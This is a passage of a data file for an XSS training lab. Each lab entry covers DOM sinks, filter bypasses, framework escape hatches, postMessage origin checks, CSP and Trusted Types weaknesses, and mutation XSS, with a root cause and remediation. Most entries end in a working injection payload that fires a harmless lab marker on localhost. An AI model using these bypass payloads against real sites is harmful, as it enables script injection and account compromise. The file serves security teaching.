      "The highlighting logic transforms your input before it's rendered — but transforming isn't the same as sanitizing.",
      "Whatever HTML survives the highlighting step still gets inserted via innerHTML unescaped.",
      "Search for: <img src=x onerror=window.__labImpact('D9')>",
    ],
    rootCause:
      "An intermediate client-side processing step (highlighting matches) does not encode or strip HTML, so the eventual innerHTML sink remains just as exploitable as if the raw input were used directly.",
    remediation:
      "Encode untrusted input immediately when it enters your code, before any other processing — don't assume a transform step implicitly makes data safe unless it's specifically designed to.",
    targetPath: "/vuln/d9",
  },
  {
    id: "D10",
    title: "insertAdjacentHTML Sink",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — location.hash source, insertAdjacentHTML sink",
    built: true,
    description:
      "A notifications widget reads a message from the URL fragment and adds it to a notification list using insertAdjacentHTML rather than innerHTML — a different DOM API, same fundamental danger.",
    objective:
      "Set a URL fragment that triggers window.__labImpact('D10') when the notification is added.",
    hints: [
      "This isn't innerHTML this time — check what DOM API is actually being used to insert the notification.",
      "insertAdjacentHTML parses and inserts raw HTML exactly like innerHTML does, just with an extra 'position' argument.",
      "Try this URL fragment: #<img src=x onerror=window.__labImpact('D10')>",
    ],
    rootCause:
      "insertAdjacentHTML is used to insert untrusted content with no encoding — it's easy to audit for 'innerHTML' specifically and miss this and other equally dangerous DOM APIs.",
    remediation:
      "When auditing for DOM XSS, check every HTML-injecting sink — innerHTML, outerHTML, insertAdjacentHTML, document.write, and others — not just the most familiar one.",
    targetPath: "/vuln/d10",
  },
];

// ---------------------------------------------------------------------------
// Phase 4 — Filtering & Sanitization (built)
// ---------------------------------------------------------------------------

const FILTERS: LabContent[] = [
  {
    id: "F1",
    title: "Keyword Blacklist Bypass (Case Variation)",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — case-sensitive keyword blacklist",
    built: true,
    description:
      "A comment form strips the word 'script' from anything you submit, so a straightforward <script> tag gets neutralized. Test whether the filter is actually case-insensitive.",
    objective: "Post a comment that triggers window.__labImpact('F1').",
    hints: [
      "Try a plain <script> tag first and look closely at what comes back — is the word actually gone, or just the exact casing you typed?",
      "HTML tag names are not case-sensitive to the browser, but this filter's string matching might be.",
      "Comment: <ScRiPt>window.__labImpact('F1')</ScRiPt>",
    ],
    rootCause:
      "The filter removes the literal lowercase substring 'script' using a case-sensitive check, so any other capitalization sails through untouched — while the browser's HTML parser treats tag names as case-insensitive regardless.",
    remediation:
      "Filter/sanitize case-insensitively, or better, don't rely on keyword blacklists at all — use an allowlist-based HTML sanitizer.",
    targetPath: "/vuln/f1",
  },
  {
    id: "F2",
    title: "Tag Blacklist Bypass (Unexpected Tag)",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — incomplete tag blacklist",
    built: true,
    description:
      "A bio field strips a specific list of 'dangerous' tags: script, iframe, object, and embed. The developer assumed blocking those covers script execution.",
    objective: "Set a bio that triggers window.__labImpact('F2').",
    hints: [
      "The blocked list is tags, not attributes — and script execution doesn't require <script> at all.",
      "Plenty of ordinary, 'harmless-looking' tags accept event-handler attributes that run JavaScript.",
      "Bio: <img src=x onerror=window.__labImpact('F2')>",
    ],
    rootCause:
      "The filter blocks a fixed list of tag names instead of recognizing that virtually any HTML element can carry a JavaScript-executing event-handler attribute.",
    remediation:
      "Don't blacklist specific tags — use an allowlist-based sanitizer that only permits specific known-safe tags and attributes, rejecting everything else by default.",
    targetPath: "/vuln/f2",
  },
  {
    id: "F3",
    title: "Attribute Blacklist Bypass (Unlisted Event Handler)",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — incomplete event-handler blacklist",
    built: true,
    description:
      "A profile field strips the most common event-handler attributes: onclick, onerror, onload, and onmouseover. Tags themselves are left alone.",
    objective: "Trigger window.__labImpact('F3') using an event handler that isn't on the list.",
    hints: [
      "The four blocked handlers cover the 'obvious' ones people usually think of first — there are dozens of other DOM events.",
      "Some HTML attributes cause an event to fire automatically as soon as the page finishes parsing, with no user interaction needed.",
      "Try: <input autofocus onfocus=window.__labImpact('F3')>",
    ],
    rootCause:
      "The filter blocks a short, incomplete list of well-known event-handler attribute names instead of recognizing that any attribute starting with 'on' is a potential JavaScript execution point.",
    remediation:
      "Block or strip any attribute matching the pattern on* rather than maintaining a specific list of handler names, or better, use an allowlist sanitizer.",
    targetPath: "/vuln/f3",
  },
  {
    id: "F4",
    title: "Double Encoding Bypass",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — redundant double URL-decoding",
    built: true,
    description:
      "A redirect message page filters out '<script' from its message parameter before rendering it — but the value actually gets URL-decoded twice before that check completes.",
    objective: "Trigger window.__labImpact('F4') by exploiting the double-decode.",
    hints: [
      "The parameter is already URL-decoded once automatically before your code ever sees it. Check what happens if the value you send is itself URL-encoded on top of that.",
      "If the filter's check happens between the two decode steps, encoding your payload one extra time (%25 instead of %) might let it slip past as inert-looking text.",
      "Try: /vuln/f4?message=%253Cscript%253Ewindow.__labImpact('F4')%253C%252Fscript%253E",
    ],
    rootCause:
      "The value is decoded twice, but the security filter only runs once (after the first decode) — so a payload encoded one extra level looks like harmless percent-encoded text to the filter, then gets fully revealed by the second, unchecked decode.",
    remediation:
      "Decode input exactly once and filter/encode after that single, final decode — never apply a security check partway through a multi-step decoding pipeline.",
    targetPath: "/vuln/f4",
  },
  {
    id: "F5",
    title: "Client-Side-Only Sanitization Bypass",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — no server-side re-validation",
    built: true,
    description:
      "A feedback form sanitizes your input in the browser before showing a live preview, stripping anything that looks like a tag. That sanitization never happens again once the request reaches the server.",
    objective:
      "Get an unsanitized payload stored and rendered, triggering window.__labImpact('F5') — the preview box itself won't show it since that part IS sanitized correctly.",
    hints: [
      "The live preview in the form really is safe — that's not where the bug is. Think about what enforces that same protection once the data leaves your browser.",
      "If sanitization only happens in JavaScript running in your own browser, what happens if you send the request some other way?",
      "Send a raw POST request directly to /vuln/f5 with body message=<script>window.__labImpact('F5')</script>, bypassing the page's form entirely.",
    ],
    rootCause:
      "Sanitization is implemented only in client-side JavaScript for UX purposes (a live preview) and is never re-applied server-side, so any request that doesn't go through that JavaScript — a direct API call, a modified request, a different client entirely — bypasses it completely.",
    remediation:
      "Always sanitize/validate on the server, treating all client-side checks as a UX convenience only, never a security boundary.",
    targetPath: "/vuln/f5",
  },
  {
    id: "F6",
    title: "Sanitize-Before-Store, Not Before-Render",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — inconsistent sanitization across code paths",
    built: true,
    description:
      "A status message feature has two ways to set your status: creating a new one (which is sanitized) and updating an existing one (which, it turns out, isn't).",
    objective: "Use the update path to set a status that triggers window.__labImpact('F6').",
    hints: [
      "Creating a fresh status and sanitizing it doesn't help if there's a second code path that skips the same check.",
      "Set an initial (harmless) status first, then look for a separate way to update it rather than creating a new one.",
      "Update your status to: <script>window.__labImpact('F6')</script>",
    ],
    rootCause:
      "Sanitization was implemented on the 'create' code path but the 'update' code path was added later (or by a different developer) and never received the same treatment — a common real-world consequence of enforcing security per-feature instead of centrally.",
    remediation:
      "Centralize sanitization/encoding in one shared function used by every code path that touches this data, rather than re-implementing (and potentially forgetting) it per endpoint.",
    targetPath: "/vuln/f6",
  },
  {
    id: "F7",
    title: "Sanitizer Allowlist Weakness",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — overly permissive allowlist configuration",
    built: true,
    description:
      "A blog post editor uses a real allowlist-based HTML sanitizer (a solid approach in general) — but it's configured to permit <svg> elements so writers can embed simple icons, without restricting which SVG attributes are allowed.",
    objective: "Publish a post that triggers window.__labImpact('F7').",
    hints: [
      "The sanitizer really is doing allowlist filtering correctly for most tags — this is specifically about what the SVG allowance permits.",
      "SVG elements support their own event-handler attributes, just like regular HTML elements do.",
      "Post body: <svg onload=window.__labImpact('F7')>",
    ],
    rootCause:
      "The sanitizer's allowlist permits the <svg> tag (for legitimate icon embedding) without restricting it to a safe attribute subset, so SVG-specific event handlers like onload pass straight through.",
    remediation:
      "When allowlisting an element for a narrow legitimate purpose, also explicitly restrict which attributes are allowed on it — don't inherit a broad default attribute set.",
    targetPath: "/vuln/f7",
  },
  {
    id: "F8",
    title: "Parser Inconsistency Bypass",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — sanitizer/browser HTML-parsing mismatch",
    built: true,
    description:
      "A username field blocks anything matching known dangerous tag patterns using a regular expression that expects normal spacing, like <img followed by a space.",
    objective: "Set a username that triggers window.__labImpact('F8').",
    hints: [
      "The regex is looking for a very specific character between the tag name and its attributes.",
      "Browsers are more forgiving about HTML syntax than a lot of security filters assume — a forward slash in an unusual spot is treated the same as whitespace by the HTML parser.",
      "Username: <img/onerror=window.__labImpact('F8') src=x>",
    ],
    rootCause:
      "The filter's pattern-matching assumes a specific, narrow syntax (a literal space after the tag name) that doesn't match every way a browser's actual HTML parser will accept the same tag — the filter and the real renderer disagree about what counts as this tag.",
    remediation:
      "Don't write custom regex-based HTML filters — use a well-tested HTML parser/sanitizer library that interprets markup the same way browsers do.",
    targetPath: "/vuln/f8",
  },
  {
    id: "F9",
    title: "Nested/Recursive Filter Bypass",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — single-pass (non-recursive) tag removal",
    built: true,
    description:
      "A message board strips the exact substring \"<script>\" from posts — but only in a single pass over the text, not repeatedly until no more matches are found.",
    objective: "Post a message that triggers window.__labImpact('F9').",
    hints: [
      "A single-pass removal can be tricked by placing one blocked pattern *inside* another copy of itself.",
      "Think about what's left over immediately after the filter deletes the inner match — does it recombine into something new?",
      "Post: <scr<script>ipt>window.__labImpact('F9')</scr</script>ipt>",
    ],
    rootCause:
      "The filter removes one occurrence of \"<script>\" per pass instead of repeating the removal until the string stops changing, so nesting one blocked pattern inside another causes the leftover fragments to recombine into exactly the tag the filter was trying to remove.",
    remediation:
      "Either sanitize recursively until the output stabilizes (no further changes on another pass), or better, use a real HTML parser that tokenizes structure correctly instead of doing string surgery.",
    targetPath: "/vuln/f9",
  },
  {
    id: "F10",
    title: "Context-Mismatched Sanitization",
    category: "Filtering & Sanitization",
    difficulty: "Advanced",
    xssType: "Filter bypass — HTML sanitizer applied to a JavaScript-string sink",
    built: true,
    description:
      "A page embeds your nickname into an inline script as a JavaScript variable. The value genuinely is run through a real, correctly-implemented HTML sanitizer first.",
    objective: "Trigger window.__labImpact('F10') despite the sanitizer.",
    hints: [
      "The sanitizer is doing its job properly for HTML — the question is whether HTML sanitization is even the right defense for where this value actually ends up.",
      "An HTML sanitizer strips dangerous tags and attributes. It has no reason to touch a plain quote character, because a bare quote isn't dangerous in an HTML context.",
      "Nickname: \";window.__labImpact('F10');//",
    ],
    rootCause:
      "The value is sanitized for HTML context (correctly, for that context) but is actually rendered inside a JavaScript string literal — a completely different context with completely different dangerous characters. Sanitizing for the wrong context provides no protection at all.",
    remediation:
      "Match your encoding/sanitization strategy to the exact context data will be rendered in — HTML sanitization, JavaScript-string escaping, URL encoding, and CSS escaping are not interchangeable.",
    targetPath: "/vuln/f10",
  },
];

// ---------------------------------------------------------------------------
// Phase 5 — Modern Framework XSS + postMessage (built)
// ---------------------------------------------------------------------------

const FRAMEWORK: LabContent[] = [
  {
    id: "FW1",
    title: "React dangerouslySetInnerHTML Misuse",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "Framework — React, dangerouslySetInnerHTML escape hatch",
    built: true,
    description:
      "This lab is a real, live React component (this whole platform is built in React) — not a simulation. A comment box renders comments using dangerouslySetInnerHTML, React's explicit 'trust me, skip escaping' escape hatch.",
    objective: "Post a comment that triggers window.__labImpact('FW1').",
    hints: [
      "React auto-escapes everything by default — this specific field is the one exception where a developer explicitly opted out of that protection.",
      "dangerouslySetInnerHTML behaves exactly like the DOM's own innerHTML — same rules, same risk.",
      "Comment: <img src=x onerror=window.__labImpact('FW1')>",
    ],
    rootCause:
      "The component uses dangerouslySetInnerHTML to render user-supplied comment text, deliberately bypassing React's default output encoding.",
    remediation:
      "Avoid dangerouslySetInnerHTML for user-controlled content. If rich text truly must be rendered, sanitize it with a real HTML sanitizer library immediately before passing it in — never pass raw user input.",
    targetPath: "/vuln/fw1",
  },
  {
    id: "FW2",
    title: "React Ref-Based DOM Manipulation",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "Framework — React, direct DOM write via a ref (bypasses JSX escaping entirely)",
    built: true,
    description:
      "Another live React component: a notes widget. Instead of rendering your note through normal JSX (which would auto-escape it), this component grabs a direct reference to the DOM node and writes to it imperatively — stepping outside React's rendering system entirely.",
    objective: "Set a note that triggers window.__labImpact('FW2').",
    hints: [
      "This one doesn't use dangerouslySetInnerHTML anywhere — that's what makes it easy to miss in a code review. Look for a useRef combined with a direct DOM write in a useEffect.",
      "Once code reaches through a ref to touch the real DOM node directly, none of React's usual auto-escaping applies — it behaves exactly like plain innerHTML, because it is.",
      "Note: <img src=x onerror=window.__labImpact('FW2')>",
    ],
    rootCause:
      "The component uses a ref to grab the underlying DOM node and assigns user input directly to its innerHTML inside a useEffect — completely bypassing JSX's automatic escaping, with no 'dangerously' in the name to flag it during review.",
    remediation:
      "Avoid reaching into the DOM directly via refs to set content — let React render text through normal JSX (which auto-escapes), and reserve any raw-HTML necessity for a clearly-marked, sanitized path.",
    targetPath: "/vuln/fw2",
  },
  {
    id: "FW3",
    title: "Vue v-html Misuse",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "Framework — Vue, v-html directive",
    built: true,
    description:
      "A real, live Vue 3 app (vendored locally, running entirely in your browser) renders a status message using v-html — Vue's equivalent of React's dangerouslySetInnerHTML.",
    objective: "Set a status that triggers window.__labImpact('FW3').",
    hints: [
      "Vue text interpolation ({{ }}) auto-escapes by default, same as React — this field specifically opts out using a different directive.",
      "v-html inserts raw HTML with no escaping, exactly like assigning innerHTML directly.",
      "Status: <img src=x onerror=window.__labImpact('FW3')>",
    ],
    rootCause:
      "The Vue component binds user-supplied text with v-html instead of standard text interpolation, disabling Vue's default output encoding for that value.",
    remediation:
      "Avoid v-html for user-controlled content; if rich text rendering is genuinely required, sanitize it with a dedicated HTML sanitizer immediately before binding it.",
    targetPath: "/vuln/fw3",
  },
  {
    id: "FW4",
    title: "Angular bypassSecurityTrustHtml Misuse",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "Framework — Angular, DomSanitizer trust bypass (faithfully simulated)",
    built: true,
    description:
      "This lab faithfully reproduces a specific Angular vulnerability pattern rather than running a full live Angular app (Angular's modern build tooling doesn't support the lightweight, no-bundler setup this project otherwise uses). The behavior shown is exactly what the equivalent real Angular code — calling DomSanitizer.bypassSecurityTrustHtml() — would produce.",
    objective: "Set a bio that triggers window.__labImpact('FW4').",
    hints: [
      "Angular sanitizes bound HTML by default — this only becomes exploitable once a developer explicitly tells Angular to trust a value, skipping that sanitization.",
      "bypassSecurityTrustHtml does exactly what its name says: it marks a string as trusted HTML with no further checks, then it's rendered via innerHTML.",
      "Bio: <img src=x onerror=window.__labImpact('FW4')>",
    ],
    rootCause:
      "A developer explicitly called the sanitizer's trust-bypass API (DomSanitizer.bypassSecurityTrustHtml) on user-supplied input, marking it as safe and skipping Angular's built-in sanitization entirely.",
    remediation:
      "Never call bypassSecurityTrustHtml (or its sibling bypass* methods) on user-controlled data — those APIs exist for genuinely trusted, developer-authored content only.",
    targetPath: "/vuln/fw4",
  },
  {
    id: "FW5",
    title: "Client-Side Template Injection",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "Framework — client-side template injection (CSTI)",
    built: true,
    description:
      "A 'mail merge' preview tool lets you write a message template with ${ } placeholders (like 'Hi ${name}!'), evaluated entirely client-side. This is a different, more powerful bug class than ordinary DOM XSS: you're not just injecting HTML, you're injecting a JavaScript expression that gets evaluated directly.",
    objective: "Trigger window.__labImpact('FW5') via the template field.",
    hints: [
      "This isn't about HTML tags at all — look at what happens to the content inside ${ }.",
      "The template engine evaluates whatever JavaScript expression you put between ${ and } — it doesn't just substitute a variable by name.",
      "Template: Hi ${window.__labImpact('FW5')}",
    ],
    rootCause:
      "The 'template engine' evaluates the expression inside ${ } as live JavaScript (via a dynamic Function/eval-style construct) instead of only substituting a fixed set of known variable names — any user-controlled template string becomes arbitrary code execution, not just markup injection.",
    remediation:
      "Never evaluate user-supplied template strings as code. Use a templating approach that only performs safe, predefined variable substitution with no expression evaluation, or a sandboxed/allowlisted expression evaluator if dynamic expressions are genuinely required.",
    targetPath: "/vuln/fw5",
  },
  {
    id: "PM1",
    title: "postMessage — Missing Origin Check",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "postMessage — no event.origin validation",
    built: true,
    description:
      "A widget embeds a third-party gadget in an iframe and listens for postMessage events to update its content — without ever checking who the message came from. A simulated attacker page is running on a genuinely different origin (http://localhost:3001) so you can test this like a real attack.",
    objective: "Use the attacker page to send a postMessage that triggers window.__labImpact('PM1').",
    hints: [
      "Open http://localhost:3001/pm1.html in a new tab — that's a real page on a different origin from the target, simulating an attacker-controlled site.",
      "The attack page embeds the target and sends it a message directly — check the target's own script for a window.addEventListener('message', ...) handler and see whether it checks who sent the message.",
      "On the attack page, use the default payload (or write your own) and click 'Load target & send message'.",
    ],
    rootCause:
      "The message event listener renders message.data.html directly into the page via innerHTML with no check of event.origin at all — it trusts every message equally, regardless of source.",
    remediation:
      "Always validate event.origin against an exact allowlist of expected origins before trusting a postMessage payload, and still treat the payload itself as untrusted input requiring encoding.",
    targetPath: "/vuln/pm1",
  },
  {
    id: "PM2",
    title: "postMessage — Weak Origin Check",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "postMessage — substring-based origin validation",
    built: true,
    description:
      "A similar widget DOES check event.origin this time — using a substring check rather than an exact match. That sounds like a reasonable defense, but substring checks have a well-known gap. A simulated attacker page is running on a genuinely different origin (http://localhost:3001).",
    objective: "Use the attacker page to trigger window.__labImpact('PM2') despite the origin check.",
    hints: [
      "Open http://localhost:3001/pm2.html in a new tab — a real, different origin from the target.",
      "Check exactly how the target validates event.origin — is it comparing for equality, or just checking whether some text appears somewhere in the origin string? What does the attacker page's own origin actually look like?",
      "On the attack page, use the default payload (or write your own) and click 'Load target & send message' — the attacker origin (http://localhost:3001) shares a prefix with the trusted one the check was meant to match.",
    ],
    rootCause:
      "The handler checks that event.origin contains the substring 'localhost:300' instead of an exact match against the specific expected origin (http://localhost:3000) — any origin sharing that prefix, including the attacker's http://localhost:3001, passes the check too.",
    remediation:
      "Compare event.origin for exact equality against a specific allowlisted origin (or a small fixed list of them) — never use substring/prefix/suffix matching for origin validation.",
    targetPath: "/vuln/pm2",
  },
  {
    id: "PM3",
    title: "postMessage — Multi-Step Relay",
    category: "Modern Framework XSS",
    difficulty: "Advanced",
    xssType: "postMessage — untrusted message relayed through an intermediate frame",
    built: true,
    description:
      "A dashboard embeds a real third-party widget (served from a genuinely different origin, http://localhost:3001) in an iframe. The dashboard correctly checks the origin of messages it receives from the top-level page — but blindly relays whatever it gets from its embedded widget, without checking that one.",
    objective: "Use the embedded widget to trigger window.__labImpact('PM3').",
    hints: [
      "There are two separate message sources handled here — find the one with no validation at all by checking the target's script.",
      "The widget below the dashboard's content area isn't decorative — it's a real, separately-hosted iframe with its own controls.",
      "Type a payload into the widget's own text box and click its 'Send message to parent' button.",
    ],
    rootCause:
      "The dashboard validates messages from one source (the top-level page) but relays messages from a second source (its embedded third-party widget) with no origin check, creating a trusted path an attacker-controlled widget can walk straight through.",
    remediation:
      "Validate the origin of every postMessage listener independently, for every message source you handle — trust established for one source doesn't extend to another, especially not to embedded third-party content.",
    targetPath: "/vuln/pm3",
  },
];

// ---------------------------------------------------------------------------
// Phase 6 — CSP & Trusted Types (built)
// ---------------------------------------------------------------------------

const CSP_TT: LabContent[] = [
  {
    id: "CSP1",
    title: "Weak CSP — unsafe-inline",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "CSP bypass — unsafe-inline defeats the policy's core purpose",
    built: true,
    description:
      "This page has a real Content-Security-Policy header and a classic reflected injection point. Having *a* CSP doesn't automatically mean anything is actually blocked — check what the policy allows before assuming you're stuck.",
    objective: "Trigger window.__labImpact('CSP1') despite the CSP header being present.",
    hints: [
      "Open devtools, check the Network tab for this page's response headers, and read the Content-Security-Policy value directly.",
      "script-src includes 'unsafe-inline' — that keyword exists specifically to allow inline <script> tags and inline event handlers, which is exactly what CSP is normally meant to block.",
      "Try the same technique you'd use with no CSP at all: ?q=<script>window.__labImpact('CSP1')</script>",
    ],
    rootCause:
      "The CSP includes 'unsafe-inline' in script-src, which permits inline scripts and inline event-handler attributes — completely undermining CSP's primary XSS defense while still technically 'having a CSP'.",
    remediation:
      "Never use 'unsafe-inline' in script-src. Use nonces or hashes for legitimate inline scripts, or (better) move all scripts to external files with no inline script anywhere.",
    targetPath: "/vuln/csp1",
  },
  {
    id: "CSP2",
    title: "Weak CSP — unsafe-eval",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "CSP bypass — unsafe-eval permits a different sink than script tags",
    built: true,
    description:
      "This page's CSP does NOT include unsafe-inline — a plain injected <script> tag or event handler genuinely will be blocked here. But the policy does allow unsafe-eval, and this page has its own calculator feature that evaluates expressions.",
    objective: "Trigger window.__labImpact('CSP2') using the calculator, not a script tag.",
    hints: [
      "Confirm for yourself that a plain <script> injection is actually blocked here (check the devtools console for a CSP violation message) before looking elsewhere.",
      "unsafe-eval specifically permits eval(), new Function(), and string-based setTimeout/setInterval — look for a feature on this page that might use one of those.",
      "In the calculator field, try: window.__labImpact('CSP2')",
    ],
    rootCause:
      "The CSP allows 'unsafe-eval', so even though inline script injection is blocked, any application code path that evaluates a string as code (this page's calculator uses eval()) remains a fully live execution sink.",
    remediation:
      "Never use 'unsafe-eval'. Rewrite calculator/expression-evaluation style features to use a real parser (or a safe expression-evaluation library) instead of eval() or Function().",
    targetPath: "/vuln/csp2",
  },
  {
    id: "CSP3",
    title: "Whitelisted-Domain JSONP Bypass",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "CSP bypass — allowlisted third-party origin hosts an exploitable endpoint",
    built: true,
    description:
      "This page's CSP is strict — script-src allows only 'self' and one additional, specifically whitelisted domain (a simulated analytics/CDN partner). No unsafe-inline, no unsafe-eval. There's also a reflected injection point that lets you add new HTML to the page.",
    objective: "Trigger window.__labImpact('CSP3') by loading a script from the whitelisted domain.",
    hints: [
      "Since inline scripts are fully blocked, think about what CSP DOES allow: a <script src=\"...\"> pointed at that one extra whitelisted origin would be permitted.",
      "The whitelisted partner domain hosts a JSONP-style endpoint that reflects a callback parameter directly as executable JavaScript — CSP has no way to know that endpoint is abusable.",
      "Inject: <script src=\"http://localhost:3001/jsonp?callback=window.__labImpact('CSP3');//\"></script>",
    ],
    rootCause:
      "The CSP correctly restricts scripts to 'self' plus one trusted-looking third-party origin — but that third party hosts an endpoint that reflects a caller-supplied value directly as JavaScript, which CSP allowlisting can't protect against since the script genuinely is being loaded from an allowed origin.",
    remediation:
      "Audit any allowlisted script-src origin for endpoints that reflect user input as JavaScript (JSONP-style APIs especially) — an allowlisted origin is only as safe as everything it's willing to serve.",
    targetPath: "/vuln/csp3",
  },
  {
    id: "CSP4",
    title: "Nonce Reuse Mistake",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "CSP bypass — the nonce is not regenerated per request",
    built: true,
    description:
      "This page uses a nonce-based CSP (script-src 'self' 'nonce-...') and has a reflected injection point. Nonce-based CSP is normally strong specifically because the nonce should be an unpredictable, freshly-random value on every single response.",
    objective: "Trigger window.__labImpact('CSP4') by reusing the page's own nonce.",
    hints: [
      "Load this page twice (or just view source) and compare the nonce value in the CSP header / on the legitimate <script> tag both times.",
      "A nonce only provides real protection if it's unpredictable and different every time — what does it mean if it's always exactly the same value?",
      "Inject: <script nonce=\"THE_PAGE'S_ACTUAL_NONCE_VALUE\">window.__labImpact('CSP4')</script>",
    ],
    rootCause:
      "The server sends the exact same hardcoded nonce value on every response instead of generating a fresh random one per request, so any attacker who can view the page even once learns a nonce value that CSP will continue to accept.",
    remediation:
      "Generate a new cryptographically random nonce for every single response, and never cache a page's HTML (or CSP header) in a way that could serve a stale nonce.",
    targetPath: "/vuln/csp4",
  },
  {
    id: "CSP5",
    title: "Missing base-uri (Base Tag Hijack)",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "CSP bypass — missing base-uri lets a <base> tag redirect relative script loads",
    built: true,
    description:
      "This page's CSP restricts script-src to 'self' — reasonably strict. But the policy has no base-uri directive, and the page loads one of its own scripts using a relative path.",
    objective: "Trigger window.__labImpact('CSP5') by hijacking the page's relative script load.",
    hints: [
      "script-src 'self' really does block injecting a brand new script tag pointed at another origin directly — that part of the policy works as intended.",
      "Look at how the page's own legitimate script tag is written — is its src a full URL, or a relative path? A <base> tag changes what relative paths resolve against, and base-uri isn't restricting what a <base> tag is allowed to point to here.",
      "Inject before the app's script tag: <base href=\"http://localhost:3001/\">",
    ],
    rootCause:
      "The CSP has no base-uri directive, so an injected <base> tag is free to change the document's base URL. The page's own script is loaded via a relative path, so once the base URL points at an attacker-controlled origin, that 'self'-restricted-looking script tag actually loads attacker content instead.",
    remediation:
      "Always set base-uri (typically base-uri 'none' or base-uri 'self') alongside script-src — without it, a single injected <base> tag can redirect every relative resource on the page.",
    targetPath: "/vuln/csp5",
  },
  {
    id: "TT1",
    title: "Trusted Types — Weak Policy",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "Trusted Types — enforced correctly, but the registered policy is poorly implemented",
    built: true,
    description:
      "Trusted Types is fully enforced here (require-trusted-types-for 'script') and the application code correctly routes all HTML through a registered policy before assigning it to innerHTML, exactly as Trusted Types requires. Trusted Types being enforced is not the same as the policy itself being safe.",
    objective: "Post a comment that triggers window.__labImpact('TT1') despite Trusted Types being enforced.",
    hints: [
      "Confirm that a completely unprotected raw <script> injection genuinely gets rejected here — Trusted Types really is doing its job of forcing everything through the policy.",
      "The policy's own createHTML() function is what needs auditing — what exactly does it filter, and what might it have missed?",
      "Comment: <img src=x onerror=window.__labImpact('TT1')>",
    ],
    rootCause:
      "Trusted Types forces all HTML through the app's registered policy, which it does correctly — but that policy's createHTML() implementation only strips a specific list of tag names, missing that event-handler attributes on other tags are just as dangerous. Trusted Types is a control point, not an automatic sanitizer.",
    remediation:
      "Implement policy createHTML() functions using a real, well-tested HTML sanitizer library rather than custom tag-blacklist logic — Trusted Types only guarantees code went through *a* policy, not that the policy is correct.",
    targetPath: "/vuln/tt1",
  },
  {
    id: "TT2",
    title: "Trusted Types — Misconfigured Default Policy",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "Trusted Types — permissive 'default' policy silently defeats enforcement",
    built: true,
    description:
      "This page also enforces Trusted Types — but a 'default' policy has been registered that automatically applies to any plain string assigned to innerHTML anywhere in the app, without throwing an error.",
    objective: "Post a comment that triggers window.__labImpact('TT2').",
    hints: [
      "Notice that a raw <script>/<img onerror> injection does NOT throw a Trusted Types console error here, unlike a properly-locked-down page — that's suspicious on its own.",
      "A policy specifically named 'default' is special: the browser automatically calls it for any code that still passes a plain string to innerHTML — check what that default policy's createHTML() actually does with its input.",
      "Comment: <img src=x onerror=window.__labImpact('TT2')>",
    ],
    rootCause:
      "A 'default' Trusted Types policy was registered as a quick fix to stop TypeErrors on legacy code paths, but its createHTML() just returns the input unchanged with no sanitization — Trusted Types enforcement looks satisfied (no errors, no crashes) while providing zero actual protection.",
    remediation:
      "Never implement a 'default' Trusted Types policy that returns input unmodified — if a default policy exists at all, it must apply real sanitization, or legacy code should be fixed to use an explicitly-named, audited policy instead.",
    targetPath: "/vuln/tt2",
  },
  {
    id: "MX1",
    title: "Mutation XSS (mXSS)",
    category: "CSP & Trusted Types",
    difficulty: "Expert",
    xssType: "Mutation XSS — sanitizer/browser parsing context mismatch",
    built: true,
    description:
      "This page runs a genuine, real sanitizer (not a naive regex) — it parses your input into an actual DOM tree, removes anything not on a tag allowlist, and serializes the result back to a string before inserting it into the page. The sanitizer's allowlist is reasonable. The bug is more fundamental than that. Tested in Chromium-based browsers.",
    objective: "Trigger window.__labImpact('MX1') despite the real DOM-based sanitizer.",
    hints: [
      "The sanitizer parses your input in one browser parsing context (with scripting treated as disabled) and the final result gets inserted into the real page in a different context (scripting enabled). A few HTML elements parse their contents completely differently depending on that distinction.",
      "<noscript> is exactly such an element — its content model changes based on whether scripting is considered enabled. Think about what that means for something that looks like a harmless attribute value to the sanitizer.",
      "Comment: <noscript><p title=\"</noscript><img src=x onerror=window.__labImpact('MX1')>\"></noscript>",
    ],
    rootCause:
      "The sanitizer parses untrusted input in a document context where scripting is disabled, in which <noscript> parses its contents as normal nested markup (so the payload looks like an inert <p title=\"...\"> to the sanitizer). When the sanitizer's serialized output is later inserted into the real page — where scripting is enabled — <noscript> instead treats its contents as raw text terminated by the first literal '</noscript>', which appears mid-attribute-value in this payload, closing the element early and exposing the <img> tag as live markup.",
    remediation:
      "Prefer Trusted Types plus a battle-tested sanitizer library that specifically defends against mXSS (recent DOMPurify versions patch known mXSS vectors), and never re-serialize/re-parse sanitized HTML through an additional DOM round-trip.",
    targetPath: "/vuln/mx1",
  },
];

// ---------------------------------------------------------------------------
// Phase 7 — DOM Clobbering + Prototype Pollution (built)
// ---------------------------------------------------------------------------

const CLOBBER: LabContent[] = [
  {
    id: "DC1",
    title: "Basic DOM Clobbering",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "DOM Clobbering — implicit window global, script loader gadget",
    built: true,
    description:
